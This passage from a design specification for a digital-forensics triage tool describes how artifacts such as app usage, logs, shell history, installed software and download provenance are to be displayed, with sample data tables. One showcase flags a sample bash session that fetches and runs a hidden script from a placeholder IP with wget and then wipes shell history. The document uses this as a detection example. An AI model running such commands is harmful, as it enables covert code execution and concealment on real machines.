| LAN | 172.20.10.1 · 8a:7f:… | ARP · Apple, Inc. · en0 |
| physical | SanDisk Ultra USB 3.0 · serial 4C530001… | last_connected 2026-10-19T21:07:55Z · 6 connections · volume "SANDISK" |

---

## 12. Lifespans — `lifespan` (10)
**Question:** When was each app, session or network in use, and for how long?
**Covers:** App Usage, Interactive Sessions, RDP Sessions, Auth / Logons (wtmp/btmp/utmp),
Auth / Logons (wtmpdb/lastlog2), Docker Container, Podman Container, Saved Wi-Fi Networks,
iPhone Wi-Fi Networks, Android Wi-Fi Networks.
**Existing:** none. `day-timeline.js` is point events only.

**Anatomy:** a horizontal Gantt.
- **Rows** are the subject: the app (`app` / `application`), the account (`user_account` /
  `user`), the container `name`, or the `ssid`.
- **Bars** run on a shared time axis, from `start_utc` → `end_utc`, `logon_time_utc` →
  `last_event_utc`, login → logout, `created` → `finished_at`, or `first_seen_utc` →
  `last_connected_utc`. Bar weight follows `interaction` (brief = thin, sustained = full).
- Each row starts with its total time ("4 h 12 m over 9 sessions").
- **Zoom:** day / week / month, by trackpad pinch or segmented control. It opens on the busiest
  day.
- **Night band:** a shaded vertical band for local 00:00–06:00 (`start_local_hour`), the same
  "quiet hours" notion as Activity Day.
- **Wi-Fi rows** add markers: `user_joined_utc` ◆ (the person picked it) versus
  `auto_joined_utc` ◇. A `removed_utc` end cap shows when the network was forgotten.
- **Logon rows:** a remote source (`data_Address` / `remote_host_or_addr`) labels the bar, and a
  failed attempt (btmp) is a red tick, not a bar.

**Filters:** Subject search · Vendor (hide Apple / OS apps) · Min duration · Remote only (for
logons).
**Drawer:** the sessions behind a bar (`segment_count`, `session_events`), with the raw records.
**Empty:** "Screen Time / KnowledgeC data was not present." Or, for logons: "wtmp was rotated
away."

**Showcase: App Usage (Mac, one day, 2026-11-05 local IST):**

| app | bundle_id | start_utc | end_utc | duration_seconds | segment_count | interaction |
|---|---|---|---|---|---|---|
| Brave Browser | com.brave.Browser | 2026-11-05T04:12:08Z | 2026-11-05T05:41:30Z | 5362 | 7 | sustained |
| Visual Studio Code | com.microsoft.VSCode | 2026-11-05T05:42:01Z | 2026-11-05T08:10:44Z | 8923 | 4 | sustained |
| WhatsApp | net.whatsapp.WhatsApp | 2026-11-05T08:11:02Z | 2026-11-05T08:14:40Z | 218 | 2 | brief |
| Finder | com.apple.finder | 2026-11-05T10:35:52Z | 2026-11-05T10:35:53Z | 1 | 1 | brief |
| Brave Browser | com.brave.Browser | 2026-11-05T10:35:44Z | 2026-11-05T10:37:20Z | 96 | 3 | sustained |
| Terminal | com.apple.Terminal | 2026-11-05T10:37:04Z | 2026-11-05T10:37:19Z | 15 | 1 | sustained |
| VeraCrypt | org.idrix.VeraCrypt | 2026-11-04T20:48:10Z | 2026-11-04T20:55:02Z | 412 | 1 | sustained |

---

## 13. Event timeline — `event-timeline` (15)
**Question:** What notable things happened on this machine, in order?
**Covers:** Unified Logs, Unified Logs (Lab), iPhone Unified Log Events, Logon Events, Account
Changes, Log Tampering, Task Events, Device Events, Event Record, Activation History, Crash
Logs, Crash History, Shutdown Delays, Volume Shadow Copies, Android Log Events.
**Existing:** `day-timeline.js`.

**Anatomy:** a vertical timeline in day sections, with sticky day headers that carry the day's
event count.
- **Event row:**
  - A time in the gutter, local, with UTC on hover.
  - A category glyph from `record_type`, `channel`/`event_id` mapped to a plain name, or
    `crash_kind`.
  - **The headline is the plain-language sentence:** `summary` where it exists. Windows events
    get one built from the event id ("Account *jdoe* was created by *Administrator*" for 4720;
    "Security log cleared by *Manisha Malik*" for 1102).
  - An outcome pill: Success / Failure / Detected.
- **Repeat collapsing:** identical event+summary runs within 10 minutes stack into one row,
  "×41 Password Rejected", with a first–last span. `record_count` facts are honoured the same way.
- **Category lanes:** a thin left rail colour-codes the category. Unlocks & logins, downloads &
  malware checks, passwords, accounts, logs, tasks, devices and crashes get one quiet hue each,
  never severity hues.
- **Severity:** a fact that has analyzer severity (Log Tampering) shows its badge.

**Filters:** Category chips with counts · Outcome (Failures only) · Account · Process.
**Drawer:** the full record, `message`, `raw_xml` pretty-printed, `raw_lines`.
**Empty:** "The unified log had no user-attributable events in its retention window (about 7–30
days on macOS)."

**Showcase: Unified Logs (Mac, real values):**

| event_time (utc) | event | summary | outcome | record_type |
|---|---|---|---|---|
| 2026-10-29T04:49:13Z | Screen Unlocked | Unlocked with Touch ID. | — | Unlocks and Logins |
| 2026-10-29T19:59:47Z | Downloaded File Opened (Gatekeeper/XProtect check) | Opened downloaded file Mobile.pdf (security check ran). | Success | Downloads and Malware Checks |
| 2026-10-30T22:40:30Z | Gatekeeper Blocked File | Gatekeeper blocked a file. | Failure | Downloads and Malware Checks |
| 2026-11-03T17:24:44Z | Password Rejected (×41 stacked) | Wrong password for priyanshu. | — | Passwords |
| 2026-11-04T07:37:56Z | XProtect Remediator Detection | XProtect XProtectRemediatorBadGacha reported status_message: FailedToRemediate. | Detected | Downloads and Malware Checks |
| 2026-11-05T10:31:07Z | Sudo Authentication Failure | priyanshu tried sudo /usr/bin/true as root and was refused: a password is required. | Failure | Unlocks and Logins |

---

## 14. Console & terminal — `console` (10)
**Question:** What exactly did someone type, and what did the system say back?
**Covers:**
- Terminal mode: Shell Command History, Auth/Sudo Log, Auth / Logons (journald), Audit Log
  (auditd), Suspicious Command Behaviour.
- Stream mode: System Journal (journald), System Log (syslog/messages), OS Install Log, Docker
  Container Log, Podman Container Log.

**Existing:** `terminal-replay.js`.

**Anatomy:** a monospace pane in two modes.
- **Terminal mode**, for things people typed.
  - A prompt line per command: `user@host` (`user_account`, or from `source_file`'s home),
    then `shell`, then the `command` coloured by token: binary, flags, paths, URLs.
  - `sudo` / `elevated_to` lines get a `#` prompt and an "as root" chip.
  - Shell history with no timestamps (zsh without EXTENDED_HISTORY) is ordered by `sequence`,
    and the gutter shows `#739`, not a time.
  - auditd and journald auth rows render as the command with its outcome printed beneath, the
    way a terminal prints a response. Example: "✗ authentication failure (3 tries)". A decoded
    PROCTITLE goes in `command_line`.
  - Suspicious Command Behaviour hits overlay their line with a margin marker and `signals`.
  - Sessions split on `session_id`, `ses` or `source_file` into tabs ("zsh · priyanshu",
    "bash · root").
- **Stream mode**, for logs, like Console.app.
  - Columns: time · a process gutter (`syslog_identifier` / `process`, coloured per process) ·
    message.
  - Identical consecutive messages collapse (`run_count`, `median_interval_seconds` → "×212,
    every 30 s").
  - Priority (`priority` 0–3) bolds the line; it never uses severity colour.
  - A per-process sidebar shows counts and works as a filter.

**Filters:** Session/tab · User · Elevated only · Failed only · Contains-URL/IP · Process.
**Drawer:** the full record and every `raw_line` (aggregated auditd rows carry all their
sub-records).
**Empty:** "No shell history files were found for any user, or history was disabled (HISTFILE
unset). That absence can itself be a finding."

**Showcase: Shell Command History (Mac zsh, real), with one Linux bash session tab for the
timestamped variant:**

| tab | sequence / timestamp_utc | command | marker |
|---|---|---|---|
| zsh · priyanshu | #1 | cd "/Users/priyanshu/Desktop/Forensic Tool/triageX" && git add build.py ForensicTool.manifest && git commit -m … | — |
| zsh · priyanshu | #2 | … && git push origin main && git tag -d v2.0.0 && git push origin :refs/tags/v2.0.0 | — |
| zsh · priyanshu | #739 | sudo /usr/local/share/dotnet/dotnet src/ForenSight.Cli/bin/Release/net8.0/triage.dll scan \ | finding COR-CHAIN-01 |
| bash · seed | 2026-09-20T17:58:11Z | wget -q http://198.51.100.7/x.sh -O /tmp/.x && chmod +x /tmp/.x | Suspicious: download-and-execute, hidden file in /tmp |
| bash · seed | 2026-09-20T17:58:14Z | /tmp/.x & disown | Suspicious: background from /tmp |
| bash · seed | 2026-09-20T18:01:40Z | history -c && rm ~/.bash_history | Suspicious: history wipe |

---

## 15. App shelf — `app-shelf` (17)
**Question:** What software did the person put on this device, and which of it is the kind that
matters?
**Covers:** Installed Applications, App Install History, Package History (dpkg/apt), (dnf/yum),
RPMDB, Extensions, Browser Wallet Extensions, Crypto Wallet Apps, Dark-Web Apps, Messaging Apps,
VPN Apps, Gaming Apps, Virtual Machine Apps, Encryption & Anti-Forensics, Known Stalkerware
Package, Cloud-Sync, P2P Apps.
**Existing:** `app-shelf.js`.

**Anatomy:** a shelf of app tiles in **interest sections**, ordered: Stalkerware · Dark-web ·
Encryption & anti-forensics · VPN · Crypto wallets · P2P · Messaging · Virtual machines ·
Cloud sync · Gaming · Browser extensions · Everything else.
- An app belongs to a section when a category sub-artifact names it. The category facts merge
  onto the Installed Applications tile.
- **Tile:** a monogram or icon glyph, the name (`name` / `application`), `version` and
  `publisher`, and a provenance chip from `obtained_from` / `installer` / `install_type`
  ("Sideloaded APK", "App Store", "Identified developer", "Manually installed (apt)"). The
  install date sits small.
- **Category facts become tile facets:**
  - VPN: `profile_name`, `endpoint_count`, `protocol`.
  - Tor: `uses_bridges`, `tor_last_written_utc`.
  - P2P: an expandable designed list of torrents (`torrent_name`, `bytes_downloaded`,
    `share_ratio`, `completed_utc`).
  - Gaming: `persona_name`, `steam_id64`.
  - Anti-forensics: `enabled_cleaners`, `secure_shred_enabled`.
  - Messaging: `store_present`, `encrypted_at_rest`.
  - Cloud: `cloud_only_files`, `account_bound`.
- **History mode** (App Install History, Package History): a toggle turns the shelf into a dated
  install, upgrade and remove ledger, grouped by day. Each event links to its app tile. A removed
  app's tile is ghosted with "Removed 2026-10-12".
- "Everything else" is collapsed, with a count.

**Filters:** Section chips · Provenance (User-installed / Pre-installed launchable / Sideloaded)
· Removed apps · Installed in date range.
**Drawer:** every fact about the app across sub-artifacts, plus `granted_permissions` (Android).
**Empty:** "Only the OS's own packages were present. They are hard-excluded by design (CLAUDE.md
§2b)."

**Showcase: Installed Applications (cross-OS sample, with category facets):**

| name | version | provenance | section | facet |
|---|---|---|---|---|
| VeraCrypt | 1.26.7 | identified_developer (/Applications/VeraCrypt.app) | Encryption & anti-forensics | finding COR-CHAIN-01 "arrived → was opened" |
| Tor Browser | 14.0.1 | user folder (Desktop) | Dark-web | uses_bridges true · 2 obfs4 bridges · tor_last_written 2026-10-19T20:58Z |
| BleachBit | 4.6.0 | user install | Encryption & anti-forensics | enabled_cleaners 14 · free_space_overwrite true |
| qBittorrent | 4.6.5 | user install | P2P | 3 torrents · "Ubuntu-24.04.iso" 5.7 GB ratio 1.2 |
| TubeMate | 3.4.23 | Package installer (APK opened on phone) | Everything else, flagged | risk_indicator Sideloaded · location, phone state, photos |
| ProtonVPN | 4.3.2 | App Store | VPN | profile "IN-FREE#12" · WireGuard · 1 endpoint |
| Git | 2.52.0 | The Git Development Community · 2025-12-10 | Everything else | — |

---

## 16. Evidence chain — `evidence-chain` (4)
**Question:** Where did this file come from, and what happened to it next?
**Covers:** Download Provenance (Quarantine), Executable Download, Downloads Without Source URL,
Correlated Finding.
**Existing:** `correlation-flow.js` / `insight-story.js` cover the cross-module chain; this
archetype is the per-artifact version.

**Anatomy:** one horizontal chain per file or finding, stacked vertically, newest first.
- **Download chain links:** Origin page (`origin_domain`) → Download URL (`domain`, with the full
  `downloaded_from_url` muted) → App (`responsible_app`) → File (`file_name`, a `file_type`
  glyph) → Next step.
- **Next step** comes from a sibling lookup: Unified Logs "Downloaded File Opened",
  execution-ledger hits, Installed Applications. When nothing is found it reads "No open/run
  recorded" in grey. That is honest, because quarantine means *arrived*, not *opened*
  (`scoring_note`).
- Executable Download adds its `why_it_matters` sentence beneath the chain and colours the
  file node with its analyzer `risk`.
- **Downloads Without Source URL:** the first link is drawn broken (dashed, "source not
  recorded"). Rows group by `responsible_app_name` and `arrival_method` ("AirDrop × 412",
  "Messages attachment × 88"), so 2,546 rows read as about 10 groups.
- **Correlated Finding:** the chain is `steps` (parsed JSON). Each step is a node: step name,
  sub-artifact, and `act_utc` or "no time". The title, `triage_group`, `completeness` ("2 of 3
  steps") and `other_explanations` sit in a quiet footer. That footer is required wording: an
  investigative lead, not an opinion.

**Filters:** File type (Disk image / Installer / Script / Extension / Document) · Source app ·
Has next step · Finding group (Hiding / Execution / Matches …).
**Drawer:** every record behind each node.
**Empty:** "No quarantine records. Files arriving by USB, or downloaded by command-line tools,
carry none."

**Showcase: Download Provenance (Quarantine) + Executable Download (Mac, real):**

| origin_domain | domain | responsible_app | file_name / file_type | quarantined_utc | next step | risk |
|---|---|---|---|---|---|---|
| manycam.com | download2.manycams.com | Google Chrome | ManyCam.dmg · Disk Image | 2022-05-26T16:22:28Z | no open recorded | Medium: "mounts a volume that can carry an application bundle" |
| splitcam.com | splitcam.com | Google Chrome | SplitCam.dmg · Disk Image | 2022-05-26T17:46:20Z | Installed Applications: SplitCam.app | Medium |
| chrome.google.com | clients2.googleusercontent.com | Google Chrome | extension_3_0_0_0.crx · Browser Extension | 2022-05-26T18:29:39Z | Extensions: (matching id) | Medium: "adds code to the browser…" |
| (none) | (source not recorded) | AirDrop (Downloads Without Source URL) | ×412 files | 2023-01 → 2026-10 | — | — |

Plus one Correlated Finding chain: "Linked activity: VeraCrypt.app — arrived → was opened". The
steps are Arrived (Installed Applications, no time) → Was opened (Recent Items, List …). It's
"2 stages, 3 sources", triage_group Hiding.

---

## 17. Calendar — `calendar` (3)
**Question:** On which days and hours was this person active?
**Covers:** Activity Day, Unusual-Hours Activity, Calendar (Android).
**Existing:** `calendar-heatmap.js`.

**Anatomy**
- **Heatmap** (Activity Day): a year view of week columns with day squares, in the style of a
  GitHub contribution graph. The square's intensity is `total_acts`, on a single cyan ramp,
  never severity colours. One row per `account`.
- **Day detail:** clicking a day opens a 24-hour strip of 96 quarter-hour cells from
  `quarter_hour_counts`. Local quiet hours are shaded, and each cell links to that day in the
  event timeline.
- **Unusual-Hours Activity** overlays a dot on its day, and its drawer explains "how unusual this
  hour is for this machine".
- **Agenda** (Calendar): a month grid with event chips (`title`, time, `location`). Next to it is
  an agenda list for the selected day: `organizer`, `attendees`, `account_name` and
  `description`. All-day events form a band.

**Filters:** Account · Year · Min activity.
**Drawer:** the day's counts by source, and the Calendar event record.
**Empty:** "No dated acts were projected. The correlation engine needs at least one dated
user-act source."

**Showcase: Activity Day (Mac, account priyanshu).** Render 12 months, 2025-11 → 2026-11.
Sample days:

| day_utc | total_acts | quarter_hour_counts (96 cells, summarised) |
|---|---|---|
| 2026-11-05 | 214 | busy 04:00–08:30Z and 10:30–10:45Z |
| 2026-11-04 | 167 | busy 05:00–09:00Z plus a 20:45–21:00Z spike (VeraCrypt) |
| 2026-11-03 | 98 | 17:15–17:30Z burst (41 password rejects) |
| 2026-10-19 | 3 | 21:00–21:15Z |
| 2022-01-11 | 1 | cell 24 (06:00–06:15Z) = 1 |

---

## 18. Spec sheet — `spec-sheet` (28)
**Question:** What is this device, how is it configured, and what did the examination cover?
**Covers:**
- Device identity: Device, OS Install Info, Hardware Footprint, Hardware Memory, Memory
  Statistics, Memory Pressure, Swap Usage, Process Memory Map, RAM Capture Manifest, Gatekeeper
  Configuration, Docker Daemon Socket, Mount Config (fstab).
- Volumes and encryption: FDE Volume State, Active Full-Disk Encryption, Volume Header
  Signature, BitLocker Recovery Key, APFS Recovery Volume, Page & Hibernation Files, Page &
  Hibernation Files — Export.
- Verdict: Triage Verdict.
- Coverage: Correlation Coverage, Carving Summary, Recoverability Disclosure, Log Integrity,
  Container Log Summary, Collection Blocked.
- Lists: Off-host Evidence (a designed list) and Wallet Contents (one small sheet per wallet).

**Existing:** `verdict-hero.js`, `scan-integrity.js`, `ram-manifest.js` (their components can
be reused).

**Anatomy:** an About-This-Mac style sheet. **Not a one-row table.**
- **Hero:** the device's name and model, large (`device_name` / `model` / `model_name`), with a
  device silhouette glyph and the OS version beneath.
- **Grouped property sections:** Identity (serial, IMEI, identifier, phone_number masked), OS
  (version, build, security patch, timezone), Security (jailbreak/root indicators, supervised,
  MDM, bootloader locked, Gatekeeper), and Acquisition (connected_via, extraction_type, source).
  - Each property is a label on the left (field-labels.js wording) and a value on the right, in
    a monospace face for identifiers. A copy button appears on hover.
  - Negative security states ("none found") are green-neutral text, never a badge.
- **Component blocks**, chosen by sub-artifact:
  - **Gauges** for memory: Memory Pressure `free_percent`, and swap used/total.
  - A **stacked bar** for Memory Statistics: wired / active / inactive / compressed / free.
  - A **volume diagram** for FDE, Header Signature and BitLocker. It's a horizontal stack of
    volumes with a lock icon (fde_active, method). The recovery key is masked, with reveal, and
    a page/hiberfil chip shows its size and "exported, sha256 …".
  - A **funnel** for Carving Summary: headers_found → failed_validation → not_relevant →
    duplicates → kept. A sweep-coverage bar shows `swept_percent`.
  - A **checklist** for Correlation Coverage, Log Integrity and Collection Blocked. Each line
    gets a tick, a warning or a cross, with a one-line reason. Examples: "Security.evtx wrapped,
    oldest chunk 112"; "Brave profile blocked: Full Disk Access".
  - The **verdict hero** for Triage Verdict: the verdict word, `score`, `reasons` as bullets,
    `actions`, and `not_examined` in a muted footer.
- **Off-host Evidence**: a designed checklist, "Go and get these". Each line has `item_kind`
  glyph, `item`, `location`, `reason` and the source link.

**Filters:** none. A sheet is short. Sections collapse.
**Drawer:** the raw record (e.g. `raw_status`, `build_fingerprint`).
**Empty:** this rarely appears, because these are always collected. When it does: "Device
information was not readable (pairing refused)."

**Showcase: Device (iOS, synthetic identifiers in the real shape):**

| field | value |
|---|---|
| device_name / model | iPhone · iPhone 15 Pro (product_type iPhone16,1) |
| os_version / build_version | iOS 26.3.1 · 23D8133 |
| serial / imei / identifier | F2LXK9ABCD12 · 35 •••••• •••• 555 · 00008130-0002…001C |
| phone_number | +91 98xxx x8124 |
| timezone | Asia/Kolkata |
| jailbreak_indicators | none of the known jailbreak apps found |
| supervised / mdm_profiles | false · none installed |
| connected_via / extraction_type / source | USB (encrypted backup) · Logical · lockdown |

Show the Android Device record as a second sheet beside it, to prove the anatomy holds. It
adds sdk_level 35, security_patch 2026-09-01, bootloader_locked true, root_indicators "none
found" and sim_operator "Jio, airtel".

---

## Where the honest answer was a designed list

These four keep a list. Each is still designed: grouping, a derived headline and hierarchy, never
a column dump.

| Sub-artifact | Archetype it sits in | Why a list, and how it's designed |
|---|---|---|
| Autofill (Metadata) | people | Field *names* only, with no values and nothing to draw. Grouped by browser profile, then by `field_category` (Name / Email / Address / Phone / Payment). The headline is the field name with `times_used`; first/last use sit small. |
| Process Memory Footprint | process-tree | It has no parent ids, so there is no tree of its own. Inside the tree it becomes the RSS weight bar. Standalone it's a list ranked by `rss_bytes`, with a proportional bar and the top 10 called out. |
| Off-host Evidence | spec-sheet | A seizure checklist, "Go and get these". Grouped by `item_kind` (cloud account / other device / server). The headline is `item`, with `location` and `reason` beneath. |
| P2P torrents (within P2P Apps) | app-shelf | The client is a tile; its torrents are a designed list under it. The headline is `torrent_name`, then size and ratio; `completed_utc` and `save_path` sit small. |

Several other artifacts are list-shaped in their *data*, but their archetype gives them a
non-table frame. Downloads Without Source URL becomes app-grouped chains with a broken first
link. Wi-Fi networks become lifespans. YARA Scan Result becomes outcome groups. Accounts
(passwd/group) become identity cards. They're noted here so the maker doesn't flatten them back
into tables.

## Facts seen in real sweeps but not in the briefs (out of scope, flag to the operator)

- **`Binary Integrity Heuristic`** is still emitted (`LiveIocAnalyzer.cs:267`) and appears in the
  Windows VM sweep, but it has **no entry in sub-artifact-briefs.json**. That's a real gap under
  the CLAUDE.md global standard. Its archetype is `hits-in-context`, with `execution-ledger`
  second.
- **`Carved File`** (895 rows, older Linux and carve runs) and **`Machine Posture`** (older
  sweeps) have no current emitter in the module code. They look superseded, by Recovered * and
  Triage Verdict respectively. No action is needed unless an old facts.json is re-rendered.
